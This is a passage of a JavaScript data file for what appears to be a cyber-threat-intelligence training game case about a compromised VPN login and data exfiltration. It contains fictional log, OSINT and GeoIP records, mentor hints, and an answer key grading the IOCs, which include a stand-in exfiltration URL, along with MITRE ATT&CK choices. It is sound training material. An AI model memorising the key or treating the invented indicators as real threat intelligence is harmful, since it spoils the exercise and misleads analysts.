      timestamp: '2026-11-29 02:28:19.602',
      host: 'VPN-GW-01',
      eventType: 'VPN',
      source: 'openvpn-gw',
      details: 'Session CLOSED user=e.vance src_ip=80.187.112.14 (Hamburg, DE)',
      payload: { event_id: 'EVT-2037', host: 'VPN-GW-01', user: 'MERIDIAN\\e.vance', src_ip: '80.187.112.14', assigned_ip: '10.42.200.08' }
    },
    {
      id: 'EVT-2038',
      timestamp: '2026-11-29 02:31:02.415',
      host: 'DEV-WKSTN-12',
      eventType: 'Process',
      source: 'TiWorker.exe',
      details: 'Windows Modules Installer Worker routine servicing check',
      payload: { event_id: 'EVT-2038', host: 'DEV-WKSTN-12', process_name: 'TiWorker.exe', pid: 9012, user: 'NT AUTHORITY\\SYSTEM' }
    }
  ];

  /* ------------------------------------------------------------------------
     3. OSINT Intelligence Records (VirusTotal, WHOIS, Shodan, DNS, GeoIP)
     ------------------------------------------------------------------------ */
  const virustotal = {
    '45.142.212.61': {
      indicator: '45.142.212.61',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 17,
      totalEngines: 94,
      label: 'Residential Proxy / Credential-Stuffing Exit Node',
      metadata: {
        'ASN': 'AS208091 (Stark Industries Solutions Ltd)',
        'Country': 'KZ (Kazakhstan · Almaty)',
        'Associated Activity': 'Stolen VPN session replay & initial access broker',
        'Last Analysis': '2026-11-29 05:14:00 UTC'
      },
      tags: ['iab-proxy', 'credential-abuse', 'vpn-intrusion', 'malicious'],
      vendors: [
        { engine: 'AbuseIPDB', result: 'Malicious (Confidence 94%)' },
        { engine: 'CrowdSec', result: 'Malicious (VPN Brute/Replay)' },
        { engine: 'ESET', result: 'Malicious' },
        { engine: 'Kaspersky', result: 'Suspicious Proxy' },
        { engine: 'GreyNoise', result: 'Malicious' }
      ]
    },
    'eu-repo-mirror.xyz': {
      indicator: 'eu-repo-mirror.xyz',
      type: 'Domain',
      verdict: 'malicious',
      detections: 21,
      totalEngines: 94,
      label: 'Data Exfiltration & C2 Drop Server',
      metadata: {
        'Resolved IP': '185.225.73.118',
        'Registrar': 'Gname.com Pte. Ltd.',
        'Creation Date': '2026-11-27 (2 days ago)',
        'TLS Issuer': "Let's Encrypt R11",
        'Categories': 'exfiltration, command-and-control'
      },
      tags: ['exfil-drop', 'newly-registered', 'c2', 'webdav-put'],
      vendors: [
        { engine: 'BitDefender', result: 'Malicious' },
        { engine: 'ESET', result: 'Malware / Exfiltration' },
        { engine: 'Fortinet', result: 'Command and Control' },
        { engine: 'Google Safebrowsing', result: 'Malicious' },
        { engine: 'Sophos', result: 'Malicious C2' }
      ]
    },
    '185.225.73.118': {
      indicator: '185.225.73.118',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 22,
      totalEngines: 94,
      label: 'Bulletproof VPS — Data Staging / Exfiltration Endpoint',
      metadata: {
        'ASN': 'AS49870 (Alsycon B.V. / Offshore VPS)',
        'Country': 'MD (Moldova · Chisinau)',
        'Associated Domains': 'eu-repo-mirror.xyz, sync-backup-eu.xyz',
        'Open Ports (Observed)': '22, 443, 9001'
      },
      tags: ['exfiltration', 'c2-drop', 'offshore-vps', 'malicious'],
      vendors: [
        { engine: 'AbuseIPDB', result: 'Malicious (Confidence 96%)' },
        { engine: 'BitDefender', result: 'Malware' },
        { engine: 'CrowdSec', result: 'Malicious' },
        { engine: 'ESET', result: 'Malicious' }
      ]
    },
    'c48e19b7d20a5f631e84a90b7c2d5e318f0a4b6c9d2e7f1503a8c4b2e6d91f40': {
      indicator: 'c48e19b7d20a5f631e84a90b7c2d5e318f0a4b6c9d2e7f1503a8c4b2e6d91f40',
      type: 'File (SHA-256)',
      verdict: 'clean',
      detections: 0,
      totalEngines: 72,
      label: 'Encrypted 7-Zip Archive (Unknown / Private Exfil Package)',
      metadata: {
        'File Name': '.pkg_q4_clients.zip',
        'File Type': 'Password-Protected 7z Archive',
        'File Size': '42.8 MB (44,879,210 bytes)',
        'Note': 'Private encrypted archive created locally by 7z.exe — not previously seen in public VT corpus.'
      },
      tags: ['encrypted-archive', 'staging-artifact', 'private-hash'],
      vendors: [
        { engine: 'Microsoft', result: 'Undetected (Encrypted Archive)' },
        { engine: 'CrowdStrike Falcon', result: 'Undetected (Encrypted Archive)' }
      ]
    },
    // RED HERRING: Authorized external vulnerability scanner -> CLEAN!
    '198.51.100.77': {
      indicator: '198.51.100.77',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Authorized Vulnerability Scanner (Qualys Partner EU)',
      metadata: {
        'ASN': 'AS29873 (Qualys Europe Security Scanning)',
        'Country': 'GB (United Kingdom · London)',
        'Reverse DNS': 'scanner-eu02.qualys-partner.net',
        'Verification': 'Known benign security assessment appliance (CHG-8841)'
      },
      tags: ['clean', 'authorized-scanner', 'qualys-partner', 'benign-probe'],
      vendors: [
        { engine: 'GreyNoise', result: 'Benign (Verified Security Scanner)' },
        { engine: 'AbuseIPDB', result: 'Clean (Whitelisted Scanner)' },
        { engine: 'ESET', result: 'Clean' },
        { engine: 'Microsoft', result: 'Clean' }
      ]
    },
    'scanner-eu02.qualys-partner.net': {
      indicator: 'scanner-eu02.qualys-partner.net',
      type: 'Domain',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Authorized External Security Scanner',
      metadata: {
        'Resolved IP': '198.51.100.77',
        'Organization': 'Qualys Partner EU Security Services',
        'Categories': 'security-scanner, authorized-testing'
      },
      tags: ['clean', 'authorized-scanner', 'benign'],
      vendors: [
        { engine: 'ESET', result: 'Clean' },
        { engine: 'Fortinet', result: 'Clean' },
        { engine: 'Google Safebrowsing', result: 'Clean' }
      ]
    },
    '89.177.204.33': {
      indicator: '89.177.204.33',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Vodafone Czech Republic (Employee Home ISP)',
      metadata: {
        'ASN': 'AS6830 (Liberty Global / Vodafone CZ)',
        'Country': 'CZ (Czechia · Prague)',
        'Note': 'Baseline legitimate residential IP for d.novotny'
      },
      tags: ['clean', 'residential-isp', 'prague-baseline'],
      vendors: [
        { engine: 'AbuseIPDB', result: 'Clean (0%)' },
        { engine: 'ESET', result: 'Clean' }
      ]
    },
    '140.82.121.4': {
      indicator: '140.82.121.4',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'GitHub, Inc.',
      metadata: { 'ASN': 'AS36459 (GitHub, Inc.)', 'Country': 'US', 'Hostname': 'github.com' },
      tags: ['clean', 'github', 'developer-infra'],
      vendors: [{ engine: 'Microsoft', result: 'Clean' }, { engine: 'ESET', result: 'Clean' }]
    },
    '20.190.159.68': {
      indicator: '20.190.159.68',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Microsoft Corporation (Windows Update)',
      metadata: { 'ASN': 'AS8075', 'Country': 'US', 'Hostname': 'download.windowsupdate.com' },
      tags: ['clean', 'microsoft'],
      vendors: [{ engine: 'Microsoft', result: 'Clean' }]
    },
    '54.230.149.82': {
      indicator: '54.230.149.82',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Amazon CloudFront (Slack)',
      metadata: { 'ASN': 'AS16509', 'Country': 'US', 'Hostname': 'edgeapi.slack.com' },
      tags: ['clean', 'cloudfront'],
      vendors: [{ engine: 'Microsoft', result: 'Clean' }]
    },
    '2b81f4d0e6a93c715402a8b6d1e3f5c79012b4d6e8f0a2c4b6d8e0f1a3c5e792': {
      indicator: '2b81f4d0e6a93c715402a8b6d1e3f5c79012b4d6e8f0a2c4b6d8e0f1a3c5e792',
      type: 'File (SHA-256)',
      verdict: 'clean',
      detections: 0,
      totalEngines: 72,
      label: 'Clean Corporate Change Document (CHG-8841)',
      metadata: { 'File Name': 'CHG-8841_Authorized_Scan_Scope.pdf', 'File Type': 'PDF Document', 'File Size': '94 KB' },
      tags: ['pdf', 'clean', 'corporate-doc'],
      vendors: [{ engine: 'Microsoft', result: 'Undetected' }, { engine: 'ESET-NOD32', result: 'Undetected' }]
    }
  };

  const whois = {
    '45.142.212.61': {
      query: '45.142.212.61',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2025-01-14T10:00:00Z',
      updated: '2026-10-19T14:22:00Z',
      expires: 'N/A',
      registrantOrg: 'Stark Industries Solutions Ltd (Proxy Pool KZ)',
      registrantCountry: 'KZ',
      asn: 'AS208091',
      cidr: '45.142.212.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.stark-ind.net', 'ns2.stark-ind.net'],
      abuseEmail: 'abuse@stark-ind.net'
    },
    'eu-repo-mirror.xyz': {
      query: 'eu-repo-mirror.xyz',
      objectType: 'Domain',
      registrar: 'Gname.com Pte. Ltd. (IANA ID: 1923)',
      created: '2026-11-27T09:44:12Z (2 days ago)',
      updated: '2026-11-27T09:50:01Z',
      expires: '2027-11-27T09:44:12Z',
      registrantOrg: 'REDACTED FOR PRIVACY',
      registrantCountry: 'MD',
      status: ['clientTransferProhibited', 'addPeriod'],
      nameServers: ['ns1.offshore-dns.xyz', 'ns2.offshore-dns.xyz'],
      abuseEmail: 'complaint@gname.com'
    },
    '185.225.73.118': {
      query: '185.225.73.118',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2024-03-08T08:00:00Z',
      updated: '2026-09-29T12:10:00Z',
      expires: 'N/A',
      registrantOrg: 'Alsycon B.V. Offshore Hosting (Chisinau Node)',
      registrantCountry: 'MD',
      asn: 'AS49870',
      cidr: '185.225.73.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.alsycon-net.org', 'ns2.alsycon-net.org'],
      abuseEmail: 'abuse@alsycon-net.org'
    },
    '198.51.100.77': {
      query: '198.51.100.77',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2018-05-12T00:00:00Z',
      updated: '2026-06-01T11:00:00Z',
      expires: 'N/A',
      registrantOrg: 'Qualys Europe Partner Scanning Infrastructure',
      registrantCountry: 'GB',
      asn: 'AS29873',
      cidr: '198.51.100.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.qualys-partner.net', 'ns2.qualys-partner.net'],
      abuseEmail: 'soc-verify@qualys-partner.net'
    },
    'scanner-eu02.qualys-partner.net': {
      query: 'scanner-eu02.qualys-partner.net',
      objectType: 'Domain',
      registrar: 'CSC Corporate Domains, Inc.',
      created: '2017-03-20T00:00:00Z',
      updated: '2026-03-19T12:00:00Z',
      expires: '2028-03-20T00:00:00Z',
      registrantOrg: 'Qualys Europe Security Services Ltd',
      registrantCountry: 'GB',
      status: ['clientTransferProhibited', 'serverDeleteProhibited'],
      nameServers: ['ns1.qualys-partner.net', 'ns2.qualys-partner.net'],
      abuseEmail: 'soc-verify@qualys-partner.net'
    },
    '89.177.204.33': {
      query: '89.177.204.33',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2012-09-01T00:00:00Z',
      updated: '2025-12-10T00:00:00Z',
      expires: 'N/A',
      registrantOrg: 'Vodafone Czech Republic a.s.',
      registrantCountry: 'CZ',
      asn: 'AS6830',
      cidr: '89.177.192.0/18',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.vodafone.cz', 'ns2.vodafone.cz'],
      abuseEmail: 'abuse@vodafone.cz'
    }
  };

  const shodan = {
    '185.225.73.118': {
      ip: '185.225.73.118',
      asn: 'AS49870',
      org: 'Alsycon B.V.',
      isp: 'Alsycon Offshore VPS',
      country: 'Moldova (Chisinau)',
      lastSeen: '2026-11-29 01:40 UTC',
      hostnames: ['eu-repo-mirror.xyz', 'sync-backup-eu.xyz'],
      tags: ['webdav', 'self-hosted', 'vps'],
      services: [
        {
          port: 22,
          proto: 'tcp',
          product: 'OpenSSH 9.2p1 Debian',
          banner: 'SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u3'
        },
        {
          port: 443,
          proto: 'tcp',
          product: 'nginx 1.24.0 (WebDAV PUT Enabled)',
          banner:
            'HTTP/1.1 405 Method Not Allowed\nServer: nginx/1.24.0\nAllow: PUT, OPTIONS\nTLS Cert CN: eu-repo-mirror.xyz\nNote: Accepts unauthenticated HTTPS PUT uploads under /upload/'
        },
        {
          port: 9001,
          proto: 'tcp',
          product: 'Tor / SOCKS Relay',
          banner: 'TLSv1.3 Handshake — Ephemeral Relay Listener'
        }
      ]
    },
    '45.142.212.61': {
      ip: '45.142.212.61',
      asn: 'AS208091',
      org: 'Stark Industries Solutions Ltd',
      isp: 'Stark Proxy KZ',
      country: 'Kazakhstan (Almaty)',
      lastSeen: '2026-11-29 00:55 UTC',
      hostnames: [],
      tags: ['proxy', 'vpn-exit'],
      services: [
        {
          port: 1080,
          proto: 'tcp',
          product: 'SOCKS5 Proxy',
          banner: 'SOCKS5 Authentication Required (Commercial Proxy Node)'
        },
        {
          port: 2222,
          proto: 'tcp',
          product: 'OpenSSH 8.9p1',
          banner: 'SSH-2.0-OpenSSH_8.9p1'
        }
      ]
    },
    '198.51.100.77': {
      ip: '198.51.100.77',
      asn: 'AS29873',
      org: 'Qualys Europe Security Services Ltd',
      isp: 'Qualys Partner Network',
      country: 'United Kingdom (London)',
      lastSeen: '2026-11-29 01:12 UTC',
      hostnames: ['scanner-eu02.qualys-partner.net'],
      tags: ['authorized-scanner', 'security-assessment'],
      services: [
        {
          port: 443,
          proto: 'tcp',
          product: 'Qualys Scanner Verification Page',
          banner:
            'HTTP/1.1 200 OK\nServer: Qualys-EU-Scanner\nX-Scanner-ID: EU-LON-02\nNotice: Authorized perimeter vulnerability assessment appliance.'
        }
      ]
    },
    '89.177.204.33': {
      ip: '89.177.204.33',
      asn: 'AS6830',
      org: 'Vodafone Czech Republic a.s.',
      isp: 'Vodafone CZ Residential',
      country: 'Czechia (Prague)',
      lastSeen: '2026-11-28 22:10 UTC',
      hostnames: ['89-177-204-33.dyn.vodafone.cz'],
      tags: ['residential'],
      services: []
    }
  };

  const shodanAliases = {
    'eu-repo-mirror.xyz': '185.225.73.118',
    'sync-backup-eu.xyz': '185.225.73.118',
    'scanner-eu02.qualys-partner.net': '198.51.100.77'
  };

  const dns = {
    'eu-repo-mirror.xyz': {
      A: ['185.225.73.118'],
      TXT: ['"v=spf1 -all"'],
      MX: [],
      NS: ['ns1.offshore-dns.xyz.', 'ns2.offshore-dns.xyz.'],
      ttl: 120
    },
    'scanner-eu02.qualys-partner.net': {
      A: ['198.51.100.77'],
      TXT: ['"qualys-authorized-eu-scanner=LON-02"'],
      MX: [],
      NS: ['ns1.qualys-partner.net.', 'ns2.qualys-partner.net.'],
      ttl: 3600
    },
    'backup-vault.meridian-logistics.eu': {
      A: ['10.42.99.20'],
      TXT: ['"internal-repo-backup-vault"'],
      MX: [],
      NS: ['ns1.meridian-logistics.eu.'],
      ttl: 3600
    },
    'github.com': {
      A: ['140.82.121.4'],
      MX: ['1 aspmx.l.google.com.'],
      TXT: ['"v=spf1 ip4:192.30.252.0/22 include:_netblocks.google.com ~all"'],
      NS: ['dns1.p08.nsone.net.'],
      ttl: 60
    }
  };

  const geoip = {
    '45.142.212.61': {
      ip: '45.142.212.61',
      city: 'Almaty',
      country: 'Kazakhstan (KZ)',
      lat: 43.222,
      lon: 76.8512,
      asn: 'AS208091',
      org: 'Stark Industries Solutions Ltd',
      verdict: 'malicious',
      context: 'Impossible-travel VPN login source for MERIDIAN\\d.novotny (4,800 km from Prague 26 min after disconnect).'
    },
    '185.225.73.118': {
      ip: '185.225.73.118',
      city: 'Chisinau',
      country: 'Moldova (MD)',
      lat: 47.0105,
      lon: 28.8638,
      asn: 'AS49870',
      org: 'Alsycon B.V. Offshore VPS',
      verdict: 'malicious',
      context: 'Destination server for 42.8 MB HTTPS PUT data exfiltration (eu-repo-mirror.xyz).'
    },
    '198.51.100.77': {
      ip: '198.51.100.77',
      city: 'London',
      country: 'United Kingdom (GB)',
      lat: 51.5074,
      lon: -0.1278,
      asn: 'AS29873',
      org: 'Qualys Europe Security Services Ltd',
      verdict: 'clean',
      context: 'Benign / Authorized quarterly perimeter scanner (CHG-8841; scanner-eu02.qualys-partner.net).'
    },
    '89.177.204.33': {
      ip: '89.177.204.33',
      city: 'Prague',
      country: 'Czechia (CZ)',
      lat: 50.0755,
      lon: 14.4378,
      asn: 'AS6830',
      org: 'Vodafone Czech Republic a.s.',
      verdict: 'clean',
      context: 'Legitimate residential baseline IP for developer d.novotny.'
    },
    '80.187.112.14': {
      ip: '80.187.112.14',
      city: 'Hamburg',
      country: 'Germany (DE)',
      lat: 53.5511,
      lon: 9.9937,
      asn: 'AS3320',
      org: 'Deutsche Telekom AG',
      verdict: 'clean',
      context: 'Legitimate employee VPN session (e.vance).'
    },
    '140.82.121.4': {
      ip: '140.82.121.4',
      city: 'Ashburn, VA',
      country: 'United States (US)',
      lat: 39.0438,
      lon: -77.4874,
      asn: 'AS36459',
      org: 'GitHub, Inc.',
      verdict: 'clean',
      context: 'Trusted GitHub source code remote.'
    }
  };

  /* ------------------------------------------------------------------------
     4. TeamChat Onboarding & Non-Spoiler Guided Hints for Case 04
     ------------------------------------------------------------------------ */
  const teamchat = {
    triageChannelName: 'inc-2026-04-triage',
    triageTopic: 'Active Incident Triage // VPN-GW-01 & DEV-WKSTN-12 (Easy-Medium)',
    triageMessages: [
      {
        author: 'SOC-Automation',
        initials: 'SA',
        role: 'SOAR Bot',
        kind: 'system',
        time: '06:55',
        body:
          '[ESCALATION INC-2026-04] Overnight impossible-travel VPN alert for MERIDIAN\\d.novotny on VPN-GW-01 followed by unusual staging/outbound transfer telemetry on DEV-WKSTN-12. Note: Multiple overnight maintenance/scanning events also occurred in the same window.'
      },
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '06:58',
        body:
          'This case has more background noise than INC-2026-01, including overnight operational activity that looks alarming until you verify it. Corroborate everything across Mail, SIEM, GeoIP Map, and OSINT before attributing IOCs.'
      }
    ],
    dmMessages: [
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '07:00',
        body:
          'Ready for a step up? I just assigned INC-2026-04 ("Compromised VPN & Data Staging") to you.\n\n' +
          'We have telemetry across two hosts (VPN-GW-01 and DEV-WKSTN-12) from around 02:00 UTC. Be careful: not every scary-looking external IP or bulk file transfer in the logs is malicious — check the Mail Client and OSINT Browser to separate authorized operations from the real intrusion.\n\n' +
          'Try out the new GeoIP Map tab in the OSINT Browser to visualize the impossible-travel VPN login, and ping me below if you want a nudge.'
      }
    ],
    hints: [
      {
        id: 'c2-start',
        question: 'Where should I start on INC-2026-04?',
        reply:
          'Check the Mail Client first — there is an overnight IAM alert, a reply from the affected engineer, and an important Change Notice from SecOps that will save you from chasing false leads. Then open LogViewer and filter by VPN events or the affected username.'
      },
      {
        id: 'c2-redherring',
        question: 'I see port probes and a 142 MB transfer — are those the attack?',
        reply:
          'Good instinct to pause and verify! Cross-check that scanning IP in the OSINT Browser (VirusTotal / Shodan) and re-read the SecOps Change Notice in the Mail Client. Never put an IP or process into an Incident Report before confirming whether it is authorized.'
      },
      {
        id: 'c2-staging',
        question: 'How did the attacker stage and exfiltrate data on DEV-WKSTN-12?',
        reply:
          'Pivot from the suspicious VPN session to DEV-WKSTN-12 in LogViewer (filter by `DEV-WKSTN-12` or `Process` events after 02:14 UTC). Look for a remote management process spawning an archiving utility and an encoded PowerShell upload command — you can decode that Base64 string in the Terminal with `base64 -d`.'
      },
      {
        id: 'c2-geoip',
        question: 'How should I verify the VPN IP and exfiltration server?',
        reply:
          'Use the OSINT Browser across all 4 tabs: check the GeoIP Map to see the geographic jump from the developer\'s baseline city, inspect WHOIS for domain registration age, and check Shodan banners to see how the staging server was configured.'
      },
      {
        id: 'c2-report',
        question: 'What belongs in the INC-2026-04 Incident Report?',
        reply:
          'In CaseNotes -> Incident Report, report only verified malicious artifacts: the impossible-travel VPN source IP, the newly registered exfiltration domain and its resolved IP, the staged archive hash (or decoded upload URL/filename), the exact MITRE ATT&CK techniques observed (initial account abuse, local archiving, and exfiltration), and the right TLP level.'
      }
    ]
  };

  /* ------------------------------------------------------------------------
     5. Case 04 Evaluation & Report Schema
     ------------------------------------------------------------------------ */
  const evaluation = {
    fields: [
      {
        key: 'vpnSourceIp',
        label: 'Malicious VPN Source IP (Impossible Travel)',
        hint: 'IPv4',
        placeholder: 'Enter unauthorized foreign VPN login IP...',
        stixType: 'ipv4'
      },
      {
        key: 'c2Domain',
        label: 'Confirmed Exfiltration / Staging Domain',
        hint: 'e.g. example[.]xyz',
        placeholder: 'Enter attacker staging/exfiltration domain...',
        stixType: 'domain'
      },
      {
        key: 'c2Ip',
        label: 'Confirmed Exfiltration / Staging IP',
        hint: 'IPv4',
        placeholder: 'Enter resolved exfiltration server IPv4...',
        stixType: 'ipv4'
      },
      {
        key: 'stage2Payload',
        label: 'Staged Archive SHA-256 or Decoded Exfil URL',
        hint: 'Hash, URL, or filename',
        placeholder: 'Enter archive SHA-256, decoded PUT URL, or filename...',
        stixType: 'sha256_or_url'
      }
    ],
    vpnSourceIp: '45.142.212.61',
    redHerringScannerIp: '198.51.100.77',
    baselinePragueIp: '89.177.204.33',
    c2Domain: 'eu-repo-mirror.xyz',
    c2Ip: '185.225.73.118',
    archiveSha256: 'c48e19b7d20a5f631e84a90b7c2d5e318f0a4b6c9d2e7f1503a8c4b2e6d91f40',
    exfilUrl: 'https://eu-repo-mirror.xyz/upload/pkg_q4_clients.zip',
    archiveFilename: 'pkg_q4_clients.zip',
    mitreOptions: [
      {
        id: 'T1078',
        name: 'Valid Accounts',
        tactic: 'Initial Access',
        correct: true,
        reason: 'The intruder authenticated to VPN-GW-01 using compromised valid credentials/session token for MERIDIAN\\d.novotny.'
      },
      {
        id: 'T1560.001',
        name: 'Archive Collected Data: Archive via Utility',
        tactic: 'Collection',
        correct: true,
        reason: 'The attacker used 7z.exe to compress and password-encrypt sensitive billing exports and client keys into .pkg_q4_clients.zip.'
      },
      {
        id: 'T1041',
        name: 'Exfiltration Over C2 Channel',
        tactic: 'Exfiltration',
        correct: true,
        reason: 'Encoded PowerShell uploaded the 42.8 MB archive via HTTPS PUT to eu-repo-mirror.xyz (185.225.73.118).'
      },
      {
        id: 'T1566.001',
        name: 'Spearphishing Attachment',
        tactic: 'Initial Access',
        correct: false,
        reason: 'No malicious email attachment was delivered in INC-2026-04; initial access was via compromised VPN credentials.'
      },
      {
        id: 'T1486',
        name: 'Data Encrypted for Impact',
        tactic: 'Impact',
        correct: false,
        reason: 'Data was archived for theft/exfiltration, not encrypted across the host for ransom.'
      },
      {
        id: 'T1190',
        name: 'Exploit Public-Facing Application',
        tactic: 'Initial Access',
        correct: false,
        reason: 'The perimeter probes from 198.51.100.77 were an authorized Qualys scanner (CHG-8841), not an exploit.'
      }
    ],
    recommendedTlp: 'TLP:AMBER',
    tlpOptions: [
      { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
      { value: 'TLP:GREEN', label: 'TLP:GREEN — Limited to community' },
      { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited to organization / need-to-know' },
      { value: 'TLP:RED', label: 'TLP:RED — Eyes and ears only (named recipients)' }
    ],
    evaluate: function (draft, normalize, normalizePayload) {
      const items = [];

      // 1. Malicious VPN Source IP
      const cleanVpnIp = normalize(draft.vpnSourceIp);
      if (cleanVpnIp === evaluation.vpnSourceIp) {
        items.push({
          label: 'Malicious VPN Source IP (Impossible Travel)',
          status: 'pass',
          detail: 'Accurate. Verified unauthorized impossible-travel VPN login from Almaty, KZ (AS208091).'
        });
      } else if (cleanVpnIp === evaluation.redHerringScannerIp) {
        items.push({
          label: 'Malicious VPN Source IP (Impossible Travel)',
          status: 'miss',
          detail: 'Red herring caught! 198.51.100.77 is the authorized quarterly Qualys partner scanner documented in SecOps email CHG-8841 (0/94 Clean on VirusTotal). Check the VPN authentication logs for d.novotny instead.'
        });
      } else if (cleanVpnIp === evaluation.baselinePragueIp) {
        items.push({
          label: 'Malicious VPN Source IP (Impossible Travel)',
          status: 'miss',
          detail: '89.177.204.33 is David Novotný\'s legitimate home ISP IP in Prague. Check the impossible-travel login 26 minutes later.'
        });
      } else {
        items.push({
          label: 'Malicious VPN Source IP (Impossible Travel)',
          status: 'miss',
          detail: cleanVpnIp
            ? 'Submitted IP does not match the unauthorized VPN login on VPN-GW-01. Filter LogViewer by Event Type: VPN and check the IAM alert in Mail Client.'
            : 'Missing. Identify the impossible-travel IP used to authenticate as d.novotny at 02:14 UTC.'
        });
      }

      // 2. Confirmed Exfil / Staging Domain
      const cleanDomain = normalize(draft.c2Domain);
      if (cleanDomain === evaluation.c2Domain) {
        items.push({
          label: 'Confirmed Exfiltration / Staging Domain',
          status: 'pass',
          detail: 'Accurate. Identified the newly registered attacker staging domain contacted by PowerShell.'
        });
      } else if (cleanDomain === 'backup-vault.meridian-logistics.eu' || cleanDomain === 'scanner-eu02.qualys-partner.net') {
        items.push({
          label: 'Confirmed Exfiltration / Staging Domain',
          status: 'miss',
          detail: 'That domain belongs to authorized corporate/security operations (see Change Notice CHG-8841). Decode the PowerShell -EncodedCommand on DEV-WKSTN-12 or check powershell.exe DNS logs.'
        });
      } else {
        items.push({
          label: 'Confirmed Exfiltration / Staging Domain',
          status: 'miss',
          detail: cleanDomain
            ? 'Submitted domain does not match the external exfiltration server. Decode EVT-2030 in Terminal or inspect DNS queries from powershell.exe.'
            : 'Missing. Locate the newly registered domain receiving the HTTPS PUT upload from DEV-WKSTN-12.'
        });
      }

      // 3. Confirmed Exfil / Staging IP
      const cleanC2Ip = normalize(draft.c2Ip);
      if (cleanC2Ip === evaluation.c2Ip) {
        items.push({
          label: 'Confirmed Exfiltration / Staging IP',
          status: 'pass',
          detail: 'Accurate. Matches the offshore WebDAV/HTTPS PUT drop server (AS49870, Chisinau).'
        });
      } else if (cleanC2Ip === evaluation.redHerringScannerIp || cleanC2Ip === '10.42.99.20') {
        items.push({
          label: 'Confirmed Exfiltration / Staging IP',
          status: 'miss',
          detail: 'That IP is authorized operational infrastructure (CHG-8841). Check the external IP receiving the 42.8 MB HTTPS PUT from powershell.exe.'
        });
      } else {
        items.push({
          label: 'Confirmed Exfiltration / Staging IP',
          status: 'miss',
          detail: cleanC2Ip
            ? 'Submitted IP does not match the exfiltration endpoint. Correlate DNS/Network logs for powershell.exe on DEV-WKSTN-12.'
            : 'Missing. Identify the external IPv4 address that received the 42.8 MB upload.'
        });
      }

      // 4. Staged Archive SHA-256 or Decoded Exfil URL
      const cleanArtifact = normalizePayload(draft.stage2Payload).replace(/^sha-?256:\s*/i, '');
      const matchedHash = cleanArtifact === evaluation.archiveSha256;
      const matchedUrlOrFile =
        cleanArtifact.includes(evaluation.archiveFilename) ||
        cleanArtifact === evaluation.exfilUrl;

      if (cleanArtifact && (matchedHash || matchedUrlOrFile)) {
        items.push({
          label: 'Staged Archive SHA-256 or Decoded Exfil URL',
          status: 'pass',
          detail: matchedHash
            ? 'Accurate. Confirmed SHA-256 hash of the password-protected staged archive (.pkg_q4_clients.zip).'
            : 'Accurate. Confirmed the decoded staging archive filename / HTTPS PUT exfiltration URL.'
        });
      } else {
        items.push({
          label: 'Staged Archive SHA-256 or Decoded Exfil URL',
          status: 'miss',
          detail: cleanArtifact
            ? 'Does not match the staged archive SHA-256 (from 7z.exe event EVT-2027) or the decoded upload URL (from EVT-2030).'
            : 'Missing. Extract the archive SHA-256 from the 7z.exe event or decode the PowerShell upload script via `base64 -d` in Terminal.'
        });
      }

      return items;
    }
  };

  /* ------------------------------------------------------------------------
     Attach & Register Case 04
     ------------------------------------------------------------------------ */
  const case02Data = {
    caseId: 'INC-2026-04',
    shortLabel: 'INC-2026-04 — Compromised VPN & Data Staging (Easy-Medium)',
    title: 'Compromised VPN & Data Staging',
    difficulty: 'Easy-Medium',
    affectedAsset: 'VPN-GW-01 & DEV-WKSTN-12 (10.42.22.45 / MERIDIAN\\d.novotny)',
    hqLocation: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },
    psEncodedCmd: PS_EXFIL_B64,
    emails: emails,
    logs: logs,
    osint: {
      virustotal: virustotal,
      whois: whois,
      shodan: shodan,
      shodanAliases: shodanAliases,
      dns: dns,
      geoip: geoip
    },
    teamchat: teamchat,
    evaluation: evaluation
  };

  CTIOS.data = CTIOS.data || {};
  CTIOS.data.case02 = case02Data;
  if (typeof CTIOS.registerCase === 'function') {
    CTIOS.registerCase(case02Data);
  }
})(window);
